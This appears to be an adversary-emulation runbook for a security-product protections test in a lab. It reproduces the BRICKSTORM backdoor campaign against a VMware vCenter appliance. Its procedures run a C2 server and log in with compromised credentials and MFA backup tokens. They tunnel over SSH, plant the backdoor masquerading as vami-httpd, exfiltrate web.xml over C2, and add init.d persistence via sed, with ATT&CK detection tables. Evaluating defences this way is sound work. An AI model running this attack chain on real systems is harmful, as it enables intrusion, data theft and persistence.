# Protections Test 4 Scenario

[1]:https://www.cisa.gov/news-events/analysis-reports/ar25-338a

[2]:https://www.crowdstrike.com/en-us/blog/warp-panda-cloud-threats/

[3]:https://cloud.google.com/blog/topics/threat-intelligence/ivanti-post-exploitation-lateral-movement

[4]:https://cloud.google.com/blog/topics/threat-intelligence/brickstorm-espionage-campaign

[5]:https://blog.nviso.eu/wp-content/uploads/2025/04/NVISO-BRICKSTORM-Report.pdf

[6]:https://www.picussecurity.com/resource/blog/brickstorm-malware-unc5221-targets-tech-and-legal-sectors-in-the-united-states

## Setup

### Procedures

- ☣️ Initiate an RDP session to the Kali attack host `trex (75.2.0.70)`

  | Destination | Username | Password
  |  - | - | -
  | 75.2.0.70 | op1 | Atrocious-Cathedral

- ☣️ If the C2 server is not currently running, open a bash terminal and run the
following command to start the C2 server.

  | Password
  |  -
  | Atrocious-Cathedral

  ```bash
  cd /opt/kalidev/clickfix_qilin/Resources/controlServer
  sudo chmod +x controlServer
  sudo ./controlServer -c config/protections.yml
  ```

  - ***Expected Output***

    ```text
    ...
       [INFO] 2026/07/07 13:06:54 Starting C2 handlers
       [INFO] 2026/07/07 13:06:54 [CLICKFIX] Starting clickfix Handler to listen on 75.2.0.70:8001
       [INFO] 2026/07/07 13:06:54 [CLICKFIX] Configured to use HTTP
    [SUCCESS] 2026/07/07 13:06:54 Started handler clickfix
       [INFO] 2026/07/07 13:06:54 [LUMMA] Starting lumma Handler to listen on 75.2.0.70:8003
       [INFO] 2026/07/07 13:06:54 [LUMMA] Configured to use HTTPS
       [INFO] 2026/07/07 13:06:54 [LUMMA] lumma HTTPS cert: config/limu_prot.pem.
       [INFO] 2026/07/07 13:06:54 [LUMMA] lumma HTTPS key: config/limu_prot.key
    [SUCCESS] 2026/07/07 13:06:54 Started handler lumma
       [INFO] 2026/07/07 13:06:54 [Simple File Server] Serving files from /opt/kalidev/clickfix_qilin/Resources/payloads at URL prefix /files
       [INFO] 2026/07/07 13:06:54 [Simple File Server] Starting Simple File Server on endpoint 75.2.0.70:8002
       [INFO] 2026/07/07 13:06:54 Configured Simple File Server to use HTTPS
       [INFO] 2026/07/07 13:06:54 [Simple File Server] simplefileserver HTTPS cert: config/sfs_prot.pem.
       [INFO] 2026/07/07 13:06:54 [Simple File Server] simplefileserver HTTPS key: config/sfs_prot.key
    [SUCCESS] 2026/07/07 13:06:54 Started handler simplefileserver
       [INFO] 2026/07/07 13:06:54 [BRICKSTORM] Starting brickstorm Handler to listen on 75.2.0.70:8005
       [INFO] 2026/07/07 13:06:54 [BRICKSTORM] Configured to use HTTPS / WSS
       [INFO] 2026/07/07 13:06:54 [BRICKSTORM] brickstorm HTTPS cert: config/indo_prot.pem.
       [INFO] 2026/07/07 13:06:54 [BRICKSTORM] brickstorm HTTPS key: config/indo_prot.key
    [SUCCESS] 2026/07/07 13:06:54 Started handler brickstorm
       [INFO] 2026/07/07 13:06:54 Initializing REST API server without database
       [INFO] 2026/07/07 13:06:54 Waiting for connections
    ```

- ☣️ Close any open firefox windows. Open a new bash terminal tab and run the
following command to open Firefox via proxy

  ```bash
  proxychains4 -f /etc/proxy-prot-test-4.conf firefox
  ```

## Step 1 - Initial Access and Lateral Movement

### Voice Track

The adversary logs into the victim environment SSO using previously compromised
credentials and backup MFA tokens (whitecarded). Once in the SSO environment,
the adversary logs into the Linux workstation `gigano (10.23.4.104)` via
Guacamole and browses to the VAMI management portal, logging in with additional
previously compromised credentials (whitecarded). Once in VAMI, the adversary
enables SSH for the vCenter server appliance VM. The adversary then SSHes into
the Linux EC2 vCenter host `vcenter.islasorna.org (192.168.122.66)` and the
vCenter server appliance VM and establishes an SSH tunnel between the two for
future ingress tool transfer.

### Procedures

- ☣️ In your Kali Firefox browser, browse to `https://sso.islasorna.org/` and log
in using the below domain user credentials

  | Destination | Username | Password
  |  - | - | -
  | https://sso.islasorna.org/ | pludlow | Pathway-Cliffside

- ☣️ When prompted for an MFA token, select `Select another authentication
method`, then select `Recovery keys`. Copy the first MFA token from the backup
tokens for `pludlow` obtained from the protections tests preflight checks for
the `pludlow` user at `/home/op1/pludlow_tokens.txt` in Kali. Paste the code in
the SSO login screen and press enter to log in.

- ☣️ From the SSO dashboard, open the Guacamole application in a new tab and
select the Linux workstation `gigano` to connect to it. When prompted, provide
the following credentials.

  | Destination | Username | Password
  |  - | - | -
  | gigano | pludlow | Pathway-Cliffside

- ☣️ In the RDP session to the Linux workstation, open Firefox by going to
Applications > Internet > Firefox Web Browser, and browse to
`https://vcenter.islasorna.org:5480`. Advance through any security warnings and
log in using the below credentials

  | Destination | Username | Password
  |  - | - | -
  | https://vcenter.islasorna.org:5480 | root | ATT&CKevals1

- ☣️ In the VAMI interface, navigate to the `Access` tab in the left hand menu.
Ensure SSH Login is not currently activated. Click `edit` and toggle the switch
to activate it. Press OK to save the change.

- ☣️ In your RDP session to the Linux workstation, open the terminal application
and run the following command to SSH to the Linux EC2 vCenter host `bronto` and
create an SSH tunnel between the EC2 host port 8022 and the vCenter server
appliance port 22.

  | Destination | Username | Password
  |  - | - | -
  | `10.23.3.102` | pludlow | Pathway-Cliffside

  ```bash
  ssh -L 8022:192.168.122.66:22 pludlow@10.23.3.102
  ```

- ☣️ In your SSH session to the Linux EC2 vCenter host, run the following command
to SSH to the vCenter server appliance VM

  | Destination | Username | Password
  |  - | - | -
  | `192.168.122.66` | root | ATT&CKevals1

  ```bash
  ssh root@192.168.122.66
  ```

### Reference Tables

| Tactic | Technique ID | Technique Name | Platform | Detection Criteria | Category | Stage | Red Team Activity | Hosts | Users | Source Code Links | Relevant CTI Reports
|  - | - | - | - | - | - | - | - | - | - | - | -
| Initial Access | T1133 | External Remote Services | Linux | Adversary authenticates to victim SSO as `pludlow` | Critical | Early | Adversary logs into victim SSO as `pludlow` | sabertooth (10.23.2.101) | pludlow | - | -
| Initial Access | T1078.002 | Valid Accounts: Domain Accounts | Linux | Adversary authenticates to victim SSO as `pludlow` | Critical | Early | Adversary authenticates to victim SSO using legitimate credentials for `pludlow` | sabertooth (10.23.2.101) | pludlow | - | [2], [4]
| Initial Access | T1078.002 | Valid Accounts: Domain Accounts | Linux | `pludlow` logs into `gigano (10.23.4.104)` | Critical | Early | Adversary logs into victim workstation as `pludlow` | gigano (10.23.4.104) | pludlow | - | [2], [4]
| Initial Access | T1021.001 | Remote Services: Remote Desktop Protocol | Linux | `pludlow` logs into `gigano (10.23.4.104)` over RDP | Critical | Early | Adversary RDPs into victim workstation as `pludlow` | gigano (10.23.4.104), diplo (10.23.2.103) | pludlow | - | [4]
| Initial Access | T1078.003 | Valid Accounts: Local Accounts | Linux | Adversary authenticates to VAMI as `root` | Critical | Early | Adversary authenticates to VAMI using legitimate credentials for `root` | vcenter.islasorna.org (192.168.122.66) | root | - | [2], [4]
| Lateral Movement | T1021.004 | Remote Services: SSH | Linux | Adversary enables SSH on `vcenter.islasorna.org (192.168.122.66)` | Critical | Early | Adversary enables SSH on the vCenter server appliance | vcenter.islasorna.org (192.168.122.66) | root | - | [4]
| Lateral Movement | T1021.004 | Remote Services: SSH | Linux | Adversary connects to `bronto (10.23.3.102)` over SSH | Critical | Early | Adversary SSHes to `bronto (10.23.3.102)` | bronto (10.23.3.102), gigano (10.23.4.104) | pludlow | - | [2], [4]
| Execution | T1059.004 | Command and Scripting Interpreter: Unix Shell | Linux | `pludlow` Executes bash commands | Medium | Early | Adversary executes bash commands | gigano (10.23.4.104) | pludlow | - | -
| Initial Access | T1078.003 | Valid Accounts: Local Accounts | Linux | Adversary SSHes into `bronto (10.23.3.102)` as `pludlow` | High | Early | Adversary SSHes into `bronto (10.23.3.102)` as `pludlow` | bronto (10.23.3.102) | pludlow | - | [3], [4]
| Command and Control | T1572 | Protocol Tunneling | Linux | SSH tunnel established between attacker machine port 8022 and `vcenter.islasorna.org (192.168.122.66)` port 22, through the vCenter EC2 host `bronto (10.23.3.102)`. | High | Early | Adversary creates an SSH tunnel between attacker machine port 8022 and `vcenter.islasorna.org (192.168.122.66)` port 22, through the vCenter EC2 host `bronto (10.23.3.102)` | bronto (10.23.3.102), vcenter.islasorna.org (192.168.122.66) | pludlow | - | [2]
| Lateral Movement | T1021.004 | Remote Services: SSH | Linux | Adversary connects to `vcenter.islasorna.org (192.168.122.66)` over SSH from `bronto (10.23.3.102)` | Critical | Early | Adversary SSHes to `vcenter.islasorna.org (192.168.122.66)` | bronto (10.23.3.102), vcenter.islasorna.org (192.168.122.66) | root | - | [3], [4]
| Initial Access | T1078.003 | Valid Accounts: Local Accounts | Linux | Adversary SSHes into `vcenter.islasorna.org (192.168.122.66)` as `root`, from `bronto (10.23.3.102)` | High | Early | Adversary SSHes into `vcenter.islasorna.org (192.168.122.66)` as `root` | vcenter.islasorna.org (192.168.122.66) | root | - | [3], [4]

## Step 2 - Command and Control and Exfiltration

### Voice Track

The adversary ingresses the BRICKSTORM Golang backdoor to the Linux workstation
over Guacamole and then transfers it to the vCenter server appliance VM using
the previously established SSH tunnel. The adversary then executes BRICKSTORM on
the server appliance. After delaying execution for 20 minutes, BRICKSTORM
connects to the adversary's C2 server using TLS traffic tunneled through a
secure websocket and masquerades as legitimate vCenter utilities. The adversary
then tasks BRICKSTORM to exfiltrate sensitive server files and establish
persistence via init.d.

### Procedures

- ☣️ From your RDP to the Kali Machine, open the file explorer and navigate to
`/opt/kalidev/armory_castle/Resources/payloads`. Drag the `IndoraptorEvolved` binary
into the Guacamole session to the Linux workstation `gigano (10.23.4.104)`. You
should see the file transfer status in the bottom right corner of the Linux
workstation.

- ☣️ Open a new bash terminal in the Linux workstation and run the following
command to transfer the brickstorm backdoor to the vCenter server appliance via
SCP, using the previously established SSH tunnel.

  | Destination | Username | Password
  |  - | - | -
  | `10.23.3.102` | root | ATT&CKevals1

  ```bash
  scp -P 8022 /home/pludlow/thinclient_drives/GUACFS/IndoraptorEvolved root@localhost:/etc/sysconfig/vami-httpd
  ```

- ☣️ Return to your SSH session to the vCenter server appliance VM. Run the
following command to make BRICKSTORM executable and execute it. Wait 20 minutes
for brickstorm to finish its delay prior to connecting to the C2.

  ```bash
  chmod +x /etc/sysconfig/vami-httpd;
  /etc/sysconfig/vami-httpd
  ```

  - ***Expected Output***

    ```text
    TDeB3xNKg8s07zFQDpUNbCNuxOAk/fJOty3Fxo3sqAADWQJNFvxuG8ngE9128fYLlx6TQzg86CPv02VHbDtm9f1yxXxzJFIGiCuh5/sF
    VguW/bLA+ww3fIle6lFLnNXUNL5NNMoKgKKWIEOAwuGWQES/CqpXnGRyF/AcGEo9VEciXbt5gQ91aBv/sG39FdMFosEIJ099NonOUE6SRQ+W1XrOqwT1+8UDlQOfkDg1
    BL2fZ3E/wmLxojPbYjExG3MssfyLO1p9G53aw6bi5Xia5vhggx7L17hKIVE+KbEBb+V2DUe53xvdGfmk8c+67wpUH4FWSTcEX2cWDgWSmAVHl/J/wDejcRm5BFyXvnQOrdJH1+RxyBjYB9CMgj5bq5/GKYxK/Q==
    r30qjwJuvSb3CAQtlDx1YKV3s46c8CyLzdDsB6/PA33iPD93erW4eaX69wUCLKGDr32nmplDRQI28y85AZbaLkkbroeYtNV3AzNIlODj7jrwFycXI3/jk2RcR3fun6jul9j5dYEkz919VHI9FKvD0P6sOg==
    0yOxa3ztNC8LRKxMvMbDuIlce+UwcNuwtfyjShMGdshU9ToOAlMSgmxjHVzhWAb2TRJx6UA1SvSNLtILmargUMQ9vbE4
    Mn3fj4VVCCJ/6mwceXsjbxAvs1l5EI4MUQ3wyC+L6dYfS65s6aSvMLjqNFG0pcxPmpjYdAkY1X68RQJG/YCnKOXQLMY4smbVSGqwSUqvftt5wuxIxbVNUgX2WkEvRwymLb+MWt3WwTV8iDiCcfRz
    ```

- ☣️ Switch to Kali and confirm that BRICKSTORM beaconed in successfully

- ☣️ Open a new tab in Kali and run the following command to task BRICKSTORM to
list directory contents within the vCenter server appliance VM.

  ```bash
  cd /opt/kalidev/clickfix_qilin/Resources/controlServer
  python3 ./evalsC2client.py --set-task e6e6e9ed1378586b9d0530cc5c2f14d3 '{"id":92, "endpoint":"list-dir", "filepath":"/var/lib/sso/webapps/ROOT/WEB-INF/"}'
  ```

  - ***Expected Output***

    ```text
       [TASK] 2026/07/13 20:55:04 activedirectory-context.xml
    classes
    common-context.xml
    idp-provision-context.xml
    lib
    spring
    sso-admin-context.xml
    sso-common-context.xml
    sso-groupcheck-context.xml
    sso-sameserver-context.xml
    sts-context.xml
    sun-jaxws.xml
    svcaccountmgmt-context.xml
    tokenservice-context.xml
    tomcat-ls.xml
    urlrewrite.xml
    views
    web-habackup.xml
    web.xml
    wsdl
    ```

- ☣️ Run the following command to task BRICKSTORM to exfiltrate server
configuration files.

  ```bash
  python3 ./evalsC2client.py --set-task e6e6e9ed1378586b9d0530cc5c2f14d3 '{"id":92, "endpoint":"get-file", "filepath":"/var/lib/sso/webapps/ROOT/WEB-INF/web.xml"}'
  ```

  - ***Expected Output***

    ```text
       [TASK] 2026/07/13 20:53:34 done
    ```

- ☣️ In a new bash terminal in kali, confirm the file exfiltration was successful.

  ```bash
  ls -la /opt/kalidev/clickfix_qilin/Resources/controlServer/files/web.xml
  ```

  - ***Expected Output***

    ```text
    -rw-r--r-- 1 root root 41912 Jul 10 19:50 /opt/kalidev/armory_castle/Resources/controlServer/files/web.xml
    ```

- ☣️ Run the following command to task BRICKSTORM to perform persistence by adding
itself to the  `/opt/vmware/etc/init.d/vami-lighttp` initialization script

  ```bash
  python3 ./evalsC2client.py --set-task e6e6e9ed1378586b9d0530cc5c2f14d3 '{"id":15, "args":"sed -i \"s!export TEXTDOMAIN=vami-lighttp!export TEXTDOMAIN=vami-lighttp\\n/etc/sysconfig/vami-httpd!g\" /opt/vmware/etc/init.d/vami-lighttp"}'
  ```

  - ***Expected Output***

    ```text
       [TASK] 2026/07/13 20:55:34
    ```

### Reference Tables

| Tactic | Technique ID | Technique Name | Platform | Detection Criteria | Category | Stage | Red Team Activity | Hosts | Users | Source Code Links | Relevant CTI Reports
|  - | - | - | - | - | - | - | - | - | - | - | -
| Command and Control | T1105 | Ingress Tool Transfer | Linux | `indoraptorevolved` is written to `/home/pludlow/thinclient_drives/GUACFS/IndoraptorEvolved` | High | Mid | Adversary ingresses `IndoraptorEvolved` to Linux workstation at `/home/pludlow/thinclient_drives/GUACFS/IndoraptorEvolved` | gigano (10.23.4.104), diplo (10.23.2.103) | pludlow | - | -
| Lateral Movement | T1570 | Lateral Tool Transfer | Linux | BRICKSTORM backdoor written to `/etc/sysconfig/vami-httpd` on `vcenter.islasorna.org (192.168.122.66)` through SCP | Critical | Mid | Adversary transfers BRICKSTORM to `vcenter.islasorna.org (192.168.122.66)` through SCP | bronto (10.23.3.102), vcenter.islasorna.org (192.168.122.66), gigano (10.23.4.104) | root, root | - | [2], [3], [4]
| Defense Evasion | T1036.004 | Masquerading: Masquerade Task or Service | Linux | BRICKSTORM masquerades as legitimate vCenter process `vami-httpd`. | High | Mid | Adversary names BRICKSTORM after a legitimate vCenter process `vami-httpd`. | vcenter.islasorna.org (192.168.122.66) | root | - | [1], [2], [4]
| Defense Evasion | T1027 | Obfuscated Files or Information | Linux | `vami-httpd` is an obfuscated Golang executable. | High | Mid | Adversary obfuscates `vami-httpd` using Garble. | vcenter.islasorna.org (192.168.122.66) | root | - | [4], [6]
| Defense Evasion | T1678 | Delay Execution | Linux | `vami-httpd` delays execution by sleeping. | High | Mid | BRICKSTORM delays execution prior to connecting to C2 server `johnhammondmemoirs.net` | vcenter.islasorna.org (192.168.122.66) | root | [delay execution](../Resources/brickstorm/main.go#L28) | [4], [6]
| Persistence | T1543 | Create or Modify System Process | Linux | `vami-httpd` creates a new child process that takes over for the parent when not running in intended state | High | Mid | BRICKSTORM creates a new child process that takes over for the parent when not running in intended state | vcenter.islasorna.org (192.168.122.66) | root | [main_startNew](../Resources/brickstorm/main.go#L58-L116) | [1]
| Defense Evasion | T1070.010 | Indicator Removal: Relocate Malware | Linux | `vami-httpd` copies self to a different directory if not running in intended state | High | Mid | BRICKSTORM copies self to a different directory if not running in intended state | vcenter.islasorna.org (192.168.122.66) | root | [main_startNew](../Resources/brickstorm/main.go#L58-L116), [CopySelf](../Resources/brickstorm/util/util.go#L21-L55) | [1], [3]
| Command and Control | T1071.001 | Application Layer Protocol: Web Protocols | Linux | `vami-httpd` sends an HTTPS request to `86.109.99.106:443/api` (`johnhammondmemoirs.net`). | Critical | Mid | BRICKSTORM sends initial handshake to C2 over HTTPS. | vcenter.islasorna.org (192.168.122.66) | root | [ConnectSocket](../Resources/brickstorm/wssotp/comms/comms.go#L75-L147) | [5], [6]
| Command and Control | T1573.002 | Encrypted Channel: Asymmetric Cryptography | Linux | `vami-httpd` communicates with `86.109.99.106:443` (`johnhammondmemoirs.net`) over TLS. | High | Mid | BRICKSTORM communicates with C2 over TLS. | vcenter.islasorna.org (192.168.122.66) | root | [ConnectSocket](../Resources/brickstorm/wssotp/comms/comms.go#L75-L147) | [5], [6]
| Command and Control | T1071.001 | Application Layer Protocol: Web Protocols | Linux | `vami-httpd` upgrades TLS connection to a secure websocket connection. | High | Mid | BRICKSTORM switches to a secure websocket connection to C2 | vcenter.islasorna.org (192.168.122.66) | root | [ConnectSocket](../Resources/brickstorm/wssotp/comms/comms.go#L75-L147) | [3], [5]
| Command and Control | T1572 | Protocol Tunneling | Linux | `vami-httpd` tunnels TLS within the websocket connection to `86.109.99.106:443`. | High | Mid | BRICKSTORM tunnels TLS within its websocket connection to the C2 server. | vcenter.islasorna.org (192.168.122.66) | root | [ConnectSocket](../Resources/brickstorm/wssotp/comms/comms.go#L75-L147) | [5]
| Command and Control | T1572 | Protocol Tunneling | Linux | `vami-httpd` tunnels TLS traffic within additional TLS traffic. | High | Mid | BRICKSTORM tunnels TLS traffic within additional TLS traffic. | vcenter.islasorna.org (192.168.122.66) | root | [ConnectSocket](../Resources/brickstorm/wssotp/comms/comms.go#L75-L147) | [5]
| Discovery | T1083 | File and Directory Discovery | Linux | `vami-httpd` enumerates the `/var/lib/sso/webapps/ROOT/WEB-INF/` directory | Low | Late | BRICKSTORM enumerates the `/var/lib/sso/webapps/ROOT/WEB-INF/` directory | vcenter.islasorna.org (192.168.122.66) | root | [ListDir](../Resources/brickstorm/wssotp/pkg/webserver/webserver.go#L84-L115) | [1], [4], [5], [6]
| Collection | T1005 | Data from Local System | Linux | `vami-httpd` collects and exfiltrates `/var/lib/sso/webapps/ROOT/WEB-INF/web.xml` file. | Critical | Late | BRICKSTORM collects and exfiltrates the `/var/lib/sso/webapps/ROOT/WEB-INF/web.xml` file | vcenter.islasorna.org (192.168.122.66) | root | [GetFile](../Resources/brickstorm/wssotp/pkg/webserver/webserver.go#L130-L168) | [1], [4], [5], [6]
| Exfiltration | T1041 | Exfiltration Over C2 Channel | Linux | `vami-httpd` exfiltrates `/var/lib/sso/webapps/ROOT/WEB-INF/web.xml`. | Critical | Late | BRICKSTORM exfiltrates the `/var/lib/sso/webapps/ROOT/WEB-INF/web.xml` file | vcenter.islasorna.org (192.168.122.66) | root | [GetFile](../Resources/brickstorm/wssotp/pkg/webserver/webserver.go#L130-L168) | [1], [4], [5], [6]
| Persistence | T1037 | Boot or Logon Initialization Scripts | Linux | `vami-httpd` edits the `/opt/vmware/etc/init.d/vami-lighttp` initialization script to add itself to it | Critical | Late | BRICKSTORM adds itself to the `/opt/vmware/etc/init.d/vami-lighttp` initialization script | vcenter.islasorna.org (192.168.122.66) | root | [RunShellCommand](../Resources/brickstorm/wssotp/pkg/exec/exec.go#L21-L28) | [4]

## End of Test

### Voice Track

This step includes the shutdown procedures for the end of this Protections Test

### Procedures

- In your Guacamole session to the Linux workstation, exit out of your SSH session
to the vCenter appliance. You should return to the SSH session to the Linux EC2
host. Exit out of this SSH session as well and then close all bash terminal
tabs.

- Log out of VAMI in Firefox on the Linux Workstation and close the browser.

- Log out of the Linux workstation. When you see the Guacamole disconnected
window, log out of Guacamole and close the Guacamole tab.

- Log out of the SSO dashboard and close Firefox on Kali.
